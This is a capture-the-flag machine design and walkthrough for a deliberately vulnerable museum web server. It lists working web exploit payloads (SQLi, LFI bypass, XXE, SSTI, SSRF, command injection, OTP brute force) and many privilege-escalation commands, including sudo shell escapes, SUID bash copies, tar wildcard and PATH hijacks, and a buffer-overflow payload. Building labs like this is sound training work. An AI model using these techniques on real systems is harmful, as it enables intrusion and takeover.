# Main Service Ideas

Link to Writeup: https://www.notion.so/HackTheBay-Saturn-WalkThrough-33efa5d4e5a68072820dcf22f1a8510c?source=copy_link

## Main services: 3 in totality...

### 1. Web - Three attack paths to initial access

#### a. SQLi → LFI → Weak Token → Command Injection (Path #1)
- SQLi is at `/museum`
  - Leak web admin creds via UNION-based SQLi against the `users` table
  - Hash: `d6b36bb5ffaf0abce135af5833c780aa` → cracks to `macbubba1`
- Once logged in, exploit filtered LFI at `/staff/note_viewer`
  - `....//notes/....//routes.py` → reveals `role: tester` cookie is required
  - `....//notes/....//....///__init__.py` → reveals weak token generation (LCG / `rand()` style PRNG)
- Crack the weak PRNG: Flask secret key is the **11th value** generated from `lib.srand(6781249576123)`
  - Key: `4b3527661298b526f9b035688ef0d815`
- Forge a Flask session cookie with `role: tester` using `flask-unsign`
- Perform **blind command injection** via `image_url` POST parameter in the upload feature (URL-encoded reverse/bind shell payload)

#### b. MySQL Credential Reuse → Test Endpoint Discovery → XXE → SSTI (Path #2)
- Obtain admin creds via SQLi or SSRF (see Path #1 / Path #3)
- Spray creds against MySQL: `mysql -h 10.0.142.213 -u admin -pmacbubba1 --skip-ssl`
- Enumerate `test_endpoints` DB → `endpoints` table reveals hidden path:
  `/test/administration/1f4b27274c15efd68af5b737716619a2`
- Visit that path; HTML comment reveals: `<!-- Note: Remember to sync endpoint DB with endpoints located in /opt/internal-stats-app/endpoints -->`
- Exploit **XXE** via file upload (POST) to read `/opt/internal-stats-app/endpoints`:
  ```xml
  <?xml version="1.0" encoding="UTF-8"?>
  <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///opt/internal-stats-app/endpoints"> ]>
  <contact>
    <name>&xxe;</name>
    <email>test@test.com</email>
    <message><![CDATA[test]]></message>
  </contact>
  ```
  - Result: `/test/administration/3eea869c2bd7bb605cd920cae23ba4e2`
- Navigate to new endpoint → **SSTI** via `font_size` POST parameter (hint in page source)
  - Test: `theme=dark&font_size=%7b%7b7*7%7d%7d&language=en&location=us`
  - Spawn bind shell via `self.__init__.__globals__.__builtins__.__import__('os').popen(...)` payload

#### c. SSRF → Internal API Pentest → SSTI via Artifact Description (Path #3)
- SSRF is at `/sync`
- Port-scan localhost via SSRF fuzzing (e.g. `ffuf` with `sync_url=http://127.0.0.1:FUZZ`)
  - Find open ports: **1337** (API server) and **6767** (stats/debug site)
- Enumerate port 1337 API:
  - `GET /api` → lists all public endpoints
  - `GET /api/authenticated` → lists authenticated endpoints
  - Fuzz `/api/user?username=FUZZ` against a names wordlist → discover user **jeremy**
  - `GET /api/generate-password-reset-otp?username=jeremy` → generate OTP (6 digits)
  - Brute-force `/api/reset-password?username=jeremy&password=test&otp=FUZZ` (0000–9999)
  - `GET /api/authenticate?username=jeremy&password=test` → receive authorization token
- Use token to call authenticated endpoint:
  `POST /api/authenticated/create-artifacts?authorization=[token]&name=test&description={{7*7}}&image_path=test`
- Artifact description/name is rendered by the debug site on port **6767** → **SSTI**
- From port 6767 console: run `env` to find a leaked password; read `/etc/passwd` for usernames

---

### 2. SSH
- Allow password + key-based login
- Increase `MaxAuthTries` / `MaxSessions` to support multiple concurrent players

### 3. MySQL
- Creds reused between web app and MySQL (`admin` / `macbubba1`)
- Databases and permissions:
  - `museum` — readable by `web` user (artifacts, users tables)
  - `test_endpoints` — readable by `admin` user (hidden test endpoint paths)
  - `internal_testing` — readable only by `internal_web` / root (OTPs, internal users, artifacts)

```mysql
-- Create Databases
CREATE DATABASE museum;
CREATE DATABASE test_endpoints;
CREATE DATABASE internal_testing;

-- Create users
CREATE USER 'admin'@'%' IDENTIFIED BY 'macbubba1';
CREATE USER 'web'@'%' IDENTIFIED BY 'd8e8fca2dc0f896fd7cb4cb0031ba249';
CREATE USER 'internal_web'@'%' IDENTIFIED BY 'cc7fd1a714a1aff199d8248f5f1172e8';

-- Permissions
GRANT SELECT, SHOW VIEW ON test_endpoints.* TO 'admin'@'%';
GRANT ALL PRIVILEGES ON museum.artifacts TO 'web'@'%';
GRANT SELECT ON museum.users TO 'web'@'%';
GRANT ALL PRIVILEGES ON internal_testing.* TO 'internal_web'@'%';
FLUSH PRIVILEGES;

-- Seed test_endpoints
USE test_endpoints;
CREATE TABLE endpoints (id INT AUTO_INCREMENT PRIMARY KEY, name VARCHAR(255) NOT NULL);
INSERT INTO endpoints (name) VALUES ('/test/administration/1f4b27274c15efd68af5b737716619a2');

-- Seed museum users
USE museum;
INSERT INTO users (username, password) VALUES('admin', 'd6b36bb5ffaf0abce135af5833c780aa');

-- Lock root to OS socket auth
ALTER USER 'root'@'localhost' IDENTIFIED WITH auth_socket;
```

---

## Notes
- Once done, check for these strings: "TODO", `<!--`, `#`
- Implement a crontab that deletes user images every minute
- Delete bash history

---

# Website Design

## Theme
- Saturn / Kronos — a historically-themed **museum** website

## SQLi location
- `/museum` — artifact lookup / search feature

## Admin panel features
- Add artifact entries, upload pictures, add descriptions
- Filtered LFI at `/staff/note_viewer` (path traversal with `....//` bypass)
- LFI reveals: cookie role requirement (`tester`) and weak PRNG token generation
- Additional `tester` role unlocks image-upload-via-URL feature (command injection vector)

## SSRF location
- `/sync` — "Sync with other museum websites" tab

---

# MySQL Design

## DBs + Tables
1. `test_endpoints` — readable by `admin`
   - `endpoints`
2. `museum` — readable by `web`
   - `artifacts`
   - `users`
3. `internal_testing` — readable only by `internal_web` / root
   - `users`
   - `artifacts`
   - `password_reset_otps`

## Users
1. `web` — webapp DB queries
2. `admin` — test endpoint access, creds reused for MySQL login
3. `root` — OS socket auth only

---

# Privilege Escalation

## Credentials Reference
| User | Hash |
|------|------|
| jwang | `8e8cca3885541b9ce3cd5e8b40019367` |
| jhobberland | `32865a274a65cdefaddec3e2a4cc5a59` |
| root | `5266abb1b76ea4ef4e82a8255cdc6607` |
| ubuntu | `457bffa0430e50bd4433391aac6a0ca9` |

---

## Escalation from www-data

### → jhobberland (two methods)

**Method 1 — cowsay sudo abuse:**
```bash
# sudo -l reveals: www-data ALL=(jhobberland) NOPASSWD: /usr/games/cowsay
echo 'exec "/bin/sh"' > script.pl
sudo -u jhobberland /usr/games/cowsay -f ./script.pl x
```

**Method 2 — password in hidden file:**
```bash
cat /var/www/museum-app/.tmp.txt   # contains jhobberland's password
```

**Method 3 — dash SUID (immutable, chattr removed):**
```bash
dash -p
```

---

### → jwang (two methods)

**Method 1 — env leak + python3 sudo:**
```bash
# env reveals: TMP=8e8cca3885541b9ce3cd5e8b40019367  (jwang's password hash)
# /etc/passwd confirms jwang exists
# sudo -l reveals: www-data ALL=(jwang) NOPASSWD: /usr/bin/python3
sudo -u jwang /usr/bin/python3 -c 'import os; os.execl("/bin/bash", "bash")'
```

**Method 2 — writable crontab script:**
```bash
# A crontab runs /opt/scripts/check-status.sh every minute as jwang
echo 'cp /bin/bash /tmp/bash; chmod u+s /tmp/bash;' >> /opt/scripts/check-status.sh
# wait for cron tick
/tmp/bash -p
```

---

## Escalation to root

### From any user — crackme SUID binary (`todo`, immutable, chattr removed)
```bash
# Buffer overflow ret2win
(printf '1\nAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x16\x10\x40\x00\x00\x00\x00\x00\x60\x13\x40\x00\x00\x00\x00\x00\n; /bin/bash -p\n'; cat) | todo
```

Compile flags for reference:
```bash
gcc -std=gnu89 -fno-stack-protector -z execstack -no-pie -o todo todo.c
```

---

### From jwang

**Method 1 — Root credentials in git history:**
```bash
cd ~/Documents/flask
git checkout dev
git log
git show a5b39f993e453739bc82fcd339a3d32a4a6e6c55
# reveals: -pwd=5266abb1b76ea4ef4e82a8255cdc6607
```

**Method 2 — PATH injection in root crontab:**
```bash
# /etc/crontab contains:
# PATH=/home/jwang/testing/scheduled_binaries:/usr/local/sbin:...
# */5 * * * * root chkrootkit > /var/log/chkrootkit/chkrootkit

mkdir -p /home/jwang/testing/scheduled_binaries
cd /home/jwang/testing/scheduled_binaries
echo '#!/bin/bash' > chkrootkit
echo 'cp /bin/bash /tmp/bash; chmod u+s /tmp/bash;' >> chkrootkit
chmod +x chkrootkit
# wait up to 5 minutes
/tmp/bash -p
```

---

### From jhobberland

**Method 1 — tar wildcard injection in root crontab (requires pspy to discover):**
```bash
# /etc/crontab runs: /usr/bin/tar -czf /var/backups/jhobb.tgz /home/jhobberland/*
cd ~
echo 'cp /bin/bash /tmp/bash; chmod u+s /tmp/bash;' > shell.sh
chmod +x shell.sh
touch "./--checkpoint=1"
touch "./--checkpoint-action=exec=sh shell.sh"
# wait for cron tick
/tmp/bash -p
```

**Method 2 — Command injection in `service-util` sudo script:**
```bash
# sudo -l (needs password): jhobberland ALL=(root) /usr/bin/service-util
sudo service-util gen 'myservice"; $(cp /bin/bash /tmp/bash; chmod u+s /tmp/bash); echo "'
/tmp/bash -p
```

**Method 3 — Password-protected zip containing disk image with SSH key:**
```bash
# Transfer file
scp jhobberland@10.0.142.213:/var/backups/backup.zip .

# Crack zip password
zip2john backup.zip > zip-hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt zip-hash.txt
# password: fevars
unzip backup.zip

# Mount disk image
cd backup
sudo losetup -fP bk.img
lsblk   # identify loop device
sudo mount /dev/loop1p1 /mnt/efi
sudo mount /dev/loop1p2 /mnt/linux

# Crack SSH key passphrase
sudo cd /mnt/linux/var/backups
ssh2john id_rsa > id_rsa_hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa_hash.txt
# passphrase: qwertyuiopasdfghjklzxcvbnm1234567890

# Login as root
ssh -i id_rsa root@10.0.142.213
```

---

# Internal Design

## Notes
1. System files needed:
   - Service file for Python servers
   - All services run as `www-data`
2. Config files needed for:
   - MySQL server
   - Web app (WSGI on port 80, venv support via systemd)
   - SSH (default config, increased `MaxSessions`)
3. `chattr +i` applied to immutable SUID binaries (`todo`, `dash`)
4. File permissions:
   - Everything `root:root 755`
   - Exception: `uploaded_images/` and `internal_images/` → `www-data:www-data`

## App directories
```
/var/www/museum-app
/var/www/internal-api-app
/var/www/internal-stats-app
```

## Reloading services
```bash
sudo systemctl daemon-reexec
sudo systemctl daemon-reload
sudo systemctl enable myflaskapp
sudo systemctl start myflaskapp
```

## Sudoers (`/etc/sudoers` via visudo)
```bash
# Initial access / www-data escalation
www-data ALL=(jwang)       NOPASSWD: /usr/bin/python3
www-data ALL=(jhobberland) NOPASSWD: /usr/games/cowsay

# jhobberland → root
jhobberland ALL=(root) /usr/bin/service-util
```